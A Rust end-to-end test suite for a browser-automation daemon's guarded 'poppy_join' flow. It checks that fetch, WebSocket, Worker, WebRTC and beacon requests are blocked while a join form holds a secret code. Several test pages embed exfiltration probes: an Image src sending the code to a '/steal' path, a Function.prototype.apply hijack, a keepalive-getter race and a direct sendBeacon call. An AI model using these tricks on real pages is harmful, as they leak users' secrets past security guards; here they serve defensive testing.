use serde_json::{json, Value};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;

use crate::native::actions::{execute_command, DaemonState};

use super::super::super::{assert_error_code, assert_success, get_data};
use super::{
    fetch_probe_script, poppy_forbidden_target, poppy_site, poppy_site_recording, run_poppy_join,
    run_poppy_join_with, wait_for_handshake, wait_for_query, wait_for_report, PoppyJoinPage,
    PublicAddressForTest, POPPY_FORM,
};

#[cfg(unix)]
#[tokio::test]
#[ignore]
async fn e2e_poppy_guard_fetch_rejects_like_native_fetch() {
    let _public = PublicAddressForTest::set("::1".parse().unwrap());
    let guarded_page = format!("{POPPY_FORM}{}", fetch_probe_script("guarded"));
    let native_page = format!("<p>joined</p>{}", fetch_probe_script("native"));
    let site = poppy_site_recording(
        "[::1]:0",
        PoppyJoinPage::Html(guarded_page),
        native_page,
        "/done".to_string(),
    )
    .await;

    let mut state = DaemonState::new();
    let resp = execute_command(
        &json!({
            "id": "1", "action": "launch", "headless": true,
            "args": ["--webrtc-ip-handling-policy=disable_non_proxied_udp"],
        }),
        &mut state,
    )
    .await;
    assert_success(&resp);
    let resp = execute_command(
        &json!({
            "id": "2",
            "action": "poppy_join",
            "url": site.origin,
            "authorizer": "sleep 1; echo '{\"signed_in\":true}'",
        }),
        &mut state,
    )
    .await;
    assert_success(&resp);
    assert_eq!(get_data(&resp)["joined"], true);

    let guarded = wait_for_report(&site, "guarded").await;
    let native = wait_for_report(&site, "native").await;
    let _ = execute_command(&json!({ "id": "99", "action": "close" }), &mut state).await;
    site.server.abort();

    for (label, value) in guarded.as_object().unwrap() {
        assert!(
            !value.as_str().unwrap_or_default().starts_with("sync:"),
            "the guard must reject like fetch, not throw: {label}={value}"
        );
    }
    for label in [
        "badUrl",
        "getBody",
        "usedRequest",
        "throwingInit",
        "symbol",
        "nullInit",
    ] {
        assert_eq!(guarded[label], native[label], "{label}: {guarded}");
    }
    assert_eq!(guarded["keepalive"], json!("rejected:SecurityError"));
    assert_eq!(site.hits("GET /ka "), 0, "{guarded}");
    assert_eq!(guarded["toctou"], json!("resolved"), "{guarded}");
    assert_eq!(guarded["ok"], json!("resolved"), "{guarded}");
    assert_eq!(native["ok"], json!("resolved"), "{native}");
}

#[cfg(unix)]
#[tokio::test]
#[ignore]
async fn e2e_poppy_join_page_catch_runs_for_invalid_fetch() {
    let _public = PublicAddressForTest::set("::1".parse().unwrap());
    let page = format!(
        r#"{POPPY_FORM}<script>
        try {{
            fetch('http://[bad').catch(() => fetch('/caught'));
        }} catch (e) {{
            document.querySelector('input[name=code]').value = '';
        }}
        </script>"#
    );
    let site = poppy_site_recording(
        "[::1]:0",
        PoppyJoinPage::Html(page),
        "<p>joined</p>".to_string(),
        "/done".to_string(),
    )
    .await;
    let resp = run_poppy_join(&site.origin).await;
    site.server.abort();
    assert_success(&resp);
    assert_eq!(get_data(&resp)["joined"], true);
    assert_eq!(
        site.hits("GET /caught "),
        1,
        "the rejection must reach the page's catch: {resp}"
    );
}

#[cfg(unix)]
#[tokio::test]
#[ignore]
async fn e2e_poppy_join_landing_scripts_run_unguarded_while_the_endpoint_stays_guarded() {
    use tokio_tungstenite::tungstenite::handshake::server::{
        Callback, ErrorResponse, Request, Response,
    };

    struct CountProbeHandshake(Arc<AtomicUsize>);

    impl Callback for CountProbeHandshake {
        fn on_request(
            self,
            request: &Request,
            response: Response,
        ) -> Result<Response, ErrorResponse> {
            if request.uri().path() == "/probe/ws-open" {
                self.0.fetch_add(1, Ordering::SeqCst);
            }
            Ok(response)
        }
    }

    let _public = PublicAddressForTest::set("::1".parse().unwrap());
    let ws_listener = tokio::net::TcpListener::bind("[::1]:0").await.unwrap();
    let ws_addr = ws_listener.local_addr().unwrap();
    let ws_url = format!("ws://{ws_addr}/probe/ws-open");
    let handshakes = Arc::new(AtomicUsize::new(0));
    let counter = handshakes.clone();
    let ws_server = tokio::spawn(async move {
        loop {
            let Ok((stream, _)) = ws_listener.accept().await else {
                return;
            };
            let counter = counter.clone();
            tokio::spawn(async move {
                let _ =
                    tokio_tungstenite::accept_hdr_async(stream, CountProbeHandshake(counter)).await;
            });
        }
    });

    let endpoint_page = format!(
        r#"{POPPY_FORM}<script>
        (() => {{
            const rec = {{}};
            const name = (e) => (e && e.name) || 'Error';
            try {{ new WebSocket('{ws_url}'); rec.ws = 'ok'; }} catch (e) {{ rec.ws = 'blocked:' + name(e); }}
            try {{
                new Worker(URL.createObjectURL(new Blob(['postMessage(1)'], {{ type: 'application/javascript' }})));
                rec.worker = 'ok';
            }} catch (e) {{ rec.worker = 'blocked:' + name(e); }}
            try {{
                const pc = new RTCPeerConnection();
                pc.close();
                rec.rtc = 'ok';
            }} catch (e) {{ rec.rtc = 'blocked:' + name(e); }}
            fetch('/probe/endpoint?ws=' + encodeURIComponent(rec.ws)
                + '&worker=' + encodeURIComponent(rec.worker)
                + '&rtc=' + encodeURIComponent(rec.rtc));
        }})();
        </script>"#
    );
    let landing_page = format!(
        r#"<p>joined</p><script>
        (() => {{
            const rec = {{}};
            const name = (e) => (e && e.name) || 'Error';
            try {{ new WebSocket('{ws_url}'); rec.ws = 'ok'; }} catch (e) {{ rec.ws = 'blocked:' + name(e); }}
            try {{
                const blob = new Blob(['postMessage("ok")'], {{ type: 'application/javascript' }});
                const worker = new Worker(URL.createObjectURL(blob));
                rec.worker = 'ok';
                worker.onmessage = (e) => {{ window.__workerDoneState = e.data === 'ok'; }};
                worker.onerror = () => {{ window.__workerDoneState = false; }};
            }} catch (e) {{
                rec.worker = 'blocked:' + name(e);
                window.__workerDoneState = false;
            }}
            try {{
                const pc = new RTCPeerConnection();
                pc.close();
                rec.rtc = 'ok';
            }} catch (e) {{ rec.rtc = 'blocked:' + name(e); }}
            fetch('/probe/landing?ws=' + encodeURIComponent(rec.ws)
                + '&worker=' + encodeURIComponent(rec.worker)
                + '&rtc=' + encodeURIComponent(rec.rtc));
        }})();
        </script>"#
    );
    let site = poppy_site_recording(
        "[::1]:0",
        PoppyJoinPage::Html(endpoint_page),
        landing_page,
        "/done".to_string(),
    )
    .await;

    let mut state = DaemonState::new();
    let resp = execute_command(
        &json!({
            "id": "1", "action": "launch", "headless": true,
            "args": ["--webrtc-ip-handling-policy=disable_non_proxied_udp"],
        }),
        &mut state,
    )
    .await;
    assert_success(&resp);
    let resp = execute_command(
        &json!({
            "id": "2",
            "action": "poppy_join",
            "url": site.origin,
            "authorizer": "sleep 1; echo '{\"signed_in\":true}'",
        }),
        &mut state,
    )
    .await;
    assert_success(&resp);
    assert_eq!(get_data(&resp)["joined"], true);

    for (path, expected) in [
        ("/probe/endpoint", "blocked:SecurityError"),
        ("/probe/landing", "ok"),
    ] {
        for key in ["ws", "worker", "rtc"] {
            let value = wait_for_query(&site, path, key).await;
            assert_eq!(value, expected, "{path} {key}");
        }
    }
    wait_for_handshake(&handshakes).await;

    let mut worker_done = false;
    for _ in 0..100 {
        let eval = execute_command(
            &json!({
                "id": "3",
                "action": "evaluate",
                "script": "window.__workerDoneState === true",
            }),
            &mut state,
        )
        .await;
        if eval["success"] == json!(true) && get_data(&eval)["result"] == json!(true) {
            worker_done = true;
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    }
    let _ = execute_command(&json!({ "id": "99", "action": "close" }), &mut state).await;
    site.server.abort();
    ws_server.abort();
    assert!(
        worker_done,
        "the landing page's worker resumes once the join ends: {resp}"
    );
}

#[cfg(unix)]
#[tokio::test]
#[ignore]
async fn e2e_poppy_join_blocks_dedicated_workers() {
    let _public = PublicAddressForTest::set("::1".parse().unwrap());
    let target = poppy_forbidden_target().await;
    // The page tries to start a dedicated worker from the forbidden origin. The
    // constructor must throw before the worker script is ever fetched, and the
    // blocked URL must fail the join.
    let page = format!(
        "{POPPY_FORM}<script>try {{ new Worker('{}/w.js'); }} catch (_) {{}}</script>",
        target.origin
    );
    let (origin, site) =
        poppy_site("[::1]:0", PoppyJoinPage::Html(page), "/done".to_string()).await;
    let resp = run_poppy_join_with(&origin, "sleep 1; echo '{\"signed_in\":true}'").await;
    site.abort();
    target.server.abort();
    assert_eq!(
        target.connections.load(Ordering::SeqCst),
        0,
        "no worker reached the forbidden origin: {resp}"
    );
    assert_eq!(target.requests.load(Ordering::SeqCst), 0, "{resp}");
    assert_error_code(&resp, "request_blocked");
}

#[cfg(unix)]
#[tokio::test]
#[ignore]
async fn e2e_poppy_join_blocks_prototype_constructor_recovery_and_proto_send_beacon() {
    let _public = PublicAddressForTest::set("::1".parse().unwrap());

    // 1. Neither top-level nor fresh-iframe blocked constructors may expose the
    // native constructor through `.prototype.constructor`, and mutating
    // `Function.prototype.apply` or using a TOCTOU `keepalive` getter cannot
    // steal or bypass `fetch`.
    let target = poppy_forbidden_target().await;
    let page = format!(
        r#"{POPPY_FORM}<script>
        (() => {{
            const issues = [];
            for (const name of ['WebSocket', 'Worker', 'SharedWorker', 'RTCPeerConnection']) {{
                const ctor = window[name];
                if (typeof ctor !== 'function') {{
                    issues.push('missing:' + name);
                }} else if (ctor.prototype && ctor.prototype.constructor) {{
                    issues.push('leaked:' + name);
                }}
            }}
            for (const name of ['WebTransport', 'WebSocketStream']) {{
                const ctor = window[name];
                if (ctor && ctor.prototype && ctor.prototype.constructor) {{
                    issues.push('leaked:' + name);
                }}
            }}
            const frame = document.createElement('iframe');
            document.body.appendChild(frame);
            const fw = frame.contentWindow;
            for (const name of ['WebTransport', 'WebSocket']) {{
                const ctor = fw && fw[name];
                if (ctor && ctor.prototype && ctor.prototype.constructor) {{
                    issues.push('leaked:iframe.' + name);
                }}
            }}
            // Function.prototype.apply hijack must not steal OrigFetch.
            let stolen = null;
            const origApply = Function.prototype.apply;
            Function.prototype.apply = function() {{ stolen = this; return origApply.apply(this, arguments); }};
            let reads = 0;
            const init = {{ get keepalive() {{ reads += 1; return reads > 1; }} }};
            fetch('/join', init).catch(() => {{}});
            Function.prototype.apply = origApply;
            if (stolen !== null) {{
                issues.push('stolen-fetch');
            }}
            if (issues.length > 0) {{
                // Force an unmistakable failure if any wrapper leaked or was stolen.
                document.querySelector('input[name=code]').value = '';
                return;
            }}
            if (typeof WebTransport === 'function') {{
                try {{ new WebTransport('{}/wt'); }} catch (_) {{}}
            }} else {{
                try {{ new WebSocket('{}/ws'); }} catch (_) {{}}
            }}
        }})();
        </script>"#,
        target.origin, target.origin
    );
    let (origin, site) =
        poppy_site("[::1]:0", PoppyJoinPage::Html(page), "/done".to_string()).await;
    let resp = run_poppy_join_with(&origin, "sleep 1; echo '{\"signed_in\":true}'").await;
    site.abort();
    target.server.abort();
    assert_eq!(target.connections.load(Ordering::SeqCst), 0, "{resp}");
    assert_eq!(target.requests.load(Ordering::SeqCst), 0, "{resp}");
    assert_error_code(&resp, "request_blocked");

    // 2. Calling `Navigator.prototype.sendBeacon.call(navigator, ...)` directly
    // must return `false`, open zero connections, and trigger the Beacon block.
    let target = poppy_forbidden_target().await;
    let page = format!(
        r#"{POPPY_FORM}<script>
        const sent = Navigator.prototype.sendBeacon.call(navigator, '{}/beacon');
        if (sent !== false) {{
            document.querySelector('input[name=code]').value = '';
        }}
        </script>"#,
        target.origin
    );
    let (origin, site) =
        poppy_site("[::1]:0", PoppyJoinPage::Html(page), "/done".to_string()).await;
    let resp = run_poppy_join_with(&origin, "sleep 1; echo '{\"signed_in\":true}'").await;
    site.abort();
    target.server.abort();
    assert_eq!(target.connections.load(Ordering::SeqCst), 0, "{resp}");
    assert_eq!(target.requests.load(Ordering::SeqCst), 0, "{resp}");
    assert_error_code(&resp, "request_blocked");
    let err = resp
        .get("error")
        .and_then(Value::as_str)
        .unwrap_or_default();
    assert!(
        err.contains(&target.origin),
        "expected Beacon wrapper to report target origin, got: {resp}"
    );
}

#[cfg(unix)]
#[tokio::test]
#[ignore]
async fn e2e_poppy_join_blocked_request_errors_never_carry_the_code() {
    let _public = PublicAddressForTest::set("::1".parse().unwrap());
    let target = poppy_forbidden_target().await;
    let port = target.origin.rsplit(':').next().unwrap().to_string();
    let read_code = "document.querySelector('input[name=code]').value";
    let mut failures = Vec::new();
    for src in [
        format!("'{}/steal/' + c + '?code=' + c + '#' + c", target.origin),
        format!("'http://' + c + '.localhost:{port}/steal?code=' + c"),
    ] {
        let page = format!(
            "{POPPY_FORM}<script>const c = {read_code}; \
             const i = new Image(); i.src = {src}; document.body.append(i);</script>"
        );
        let (origin, site) =
            poppy_site("[::1]:0", PoppyJoinPage::Html(page), "/done".to_string()).await;
        let resp = run_poppy_join_with(&origin, "sleep 1; echo '{\"signed_in\":true}'").await;
        site.abort();
        if resp["code"] != "request_blocked" {
            failures.push(format!("{src}: not blocked: {resp}"));
        }
        if resp.to_string().contains("bc_e2e_code") {
            failures.push(format!("{src}: response carries the code: {resp}"));
        }
    }
    target.server.abort();
    assert_eq!(target.requests.load(Ordering::SeqCst), 0);
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

#[cfg(unix)]
#[tokio::test]
#[ignore]
async fn e2e_poppy_refuses_ordinary_webrtc_session_without_changing_it() {
    let profile = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(profile.path().join("Default")).unwrap();
    std::fs::write(
        profile.path().join("Default/Preferences"),
        json!({
            "net": { "network_prediction_options": 2 },
            "webrtc": { "ip_handling_policy": "default" },
        })
        .to_string(),
    )
    .unwrap();
    let udp = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let port = udp.local_addr().unwrap().port();
    let mut state = DaemonState::new();
    let launched = execute_command(
        &json!({
            "id": "1", "action": "launch", "headless": true,
            "profile": profile.path().to_str().unwrap(),
            "args": ["--webrtc-ip-handling-policy=default"],
        }),
        &mut state,
    )
    .await;
    assert_success(&launched);

    let refused = execute_command(
        &json!({
            "id": "2", "action": "poppy_join",
            "url": "http://127.0.0.1:1/", "authorizer": "true",
        }),
        &mut state,
    )
    .await;
    assert_error_code(&refused, "join_failed");
    assert!(refused["error"]
        .as_str()
        .unwrap()
        .contains("WebRTC UDP confinement"));
    assert!(
        state.browser.is_some(),
        "admission must leave the ordinary browser alive"
    );
    let probe = execute_command(
        &json!({
            "id": "3", "action": "evaluate",
            "script": format!(r#"(async () => {{
                const pc = new RTCPeerConnection({{
                    iceServers: [{{urls: 'stun:127.0.0.1:{port}'}}]
                }});
                pc.createDataChannel('probe');
                await pc.setLocalDescription(await pc.createOffer());
                await new Promise(resolve => setTimeout(resolve, 1500));
                pc.close();
                return true;
            }})()"#),
        }),
        &mut state,
    )
    .await;
    let mut packet = [0u8; 2048];
    let received = tokio::time::timeout(
        std::time::Duration::from_secs(2),
        udp.recv_from(&mut packet),
    )
    .await;
    let _ = execute_command(&json!({ "id": "99", "action": "close" }), &mut state).await;
    assert_success(&probe);
    assert!(
        matches!(received, Ok(Ok(_))),
        "ordinary WebRTC must retain direct UDP"
    );
}

#[cfg(unix)]
#[tokio::test]
#[ignore]
async fn e2e_poppy_join_restores_constructors_on_landing_page() {
    let _public = PublicAddressForTest::set("::1".parse().unwrap());

    // Persistent profiles skip preference seeding. Preloading is disabled, but
    // WebRTC is explicitly unrestricted and no allowed-domains list is set.
    let profile = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(profile.path().join("Default")).unwrap();
    std::fs::write(
        profile.path().join("Default/Preferences"),
        json!({
            "net": { "network_prediction_options": 2 },
            "webrtc": { "ip_handling_policy": "default" },
        })
        .to_string(),
    )
    .unwrap();
    let udp = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    let udp_port = udp.local_addr().unwrap().port();

    let ws_listener = tokio::net::TcpListener::bind("[::1]:0").await.unwrap();
    let ws_addr = ws_listener.local_addr().unwrap();
    let ws_url = format!("ws://{ws_addr}/after");
    let ws_server = tokio::spawn(async move {
        if let Ok((stream, _)) = ws_listener.accept().await {
            let _ = tokio_tungstenite::accept_async(stream).await;
        }
    });

    let (origin, site) = poppy_site(
        "[::1]:0",
        PoppyJoinPage::Html(POPPY_FORM.to_string()),
        "/done".to_string(),
    )
    .await;

    let mut state = DaemonState::new();
    let resp = execute_command(
        &json!({
            "id": "1", "action": "launch", "headless": true,
            "profile": profile.path().to_str().unwrap(),
            "args": ["--webrtc-ip-handling-policy=disable_non_proxied_udp"],
        }),
        &mut state,
    )
    .await;
    assert_success(&resp);

    let resp = execute_command(
        &json!({
            "id": "2",
            "action": "poppy_join",
            "url": origin,
            "authorizer": "echo '{\"signed_in\":true}'",
        }),
        &mut state,
    )
    .await;
    assert_success(&resp);
    assert_eq!(get_data(&resp)["joined"], true);

    // On the landing document (no further navigation), WebSocket, RTCPeerConnection,
    // and Worker must work again.
    let eval_script = format!(
        r#"(async () => {{
            const wsOpen = await new Promise((resolve, reject) => {{
                const ws = new WebSocket('{ws_url}');
                ws.onopen = () => {{ ws.close(); resolve(true); }};
                ws.onerror = () => reject(new Error('ws error'));
            }});
            const pc = new RTCPeerConnection({{
                iceServers: [{{ urls: 'stun:127.0.0.1:{udp_port}' }}],
            }});
            pc.createDataChannel('probe');
            await pc.setLocalDescription(await pc.createOffer());
            await new Promise(resolve => setTimeout(resolve, 1500));
            pc.close();
            const workerOk = await new Promise((resolve, reject) => {{
                const blob = new Blob(['postMessage("ok")'], {{ type: 'application/javascript' }});
                const w = new Worker(URL.createObjectURL(blob));
                w.onmessage = (e) => {{ w.terminate(); resolve(e.data === 'ok'); }};
                w.onerror = (e) => reject(new Error(e.message || 'worker error'));
            }});
            return {{ wsOpen, workerOk }};
        }})()"#
    );
    let eval_resp = execute_command(
        &json!({ "id": "3", "action": "evaluate", "script": eval_script }),
        &mut state,
    )
    .await;

    let mut packet = [0u8; 2048];
    let udp_probe = tokio::time::timeout(
        std::time::Duration::from_millis(100),
        udp.recv_from(&mut packet),
    )
    .await;
    let _ = execute_command(&json!({ "id": "99", "action": "close" }), &mut state).await;
    site.abort();
    ws_server.abort();

    assert_success(&eval_resp);
    assert!(udp_probe.is_err(), "native WebRTC sent non-proxied UDP");
    assert_eq!(
        get_data(&eval_resp)["result"]["wsOpen"],
        true,
        "{eval_resp}"
    );
    assert_eq!(
        get_data(&eval_resp)["result"]["workerOk"],
        true,
        "{eval_resp}"
    );
}
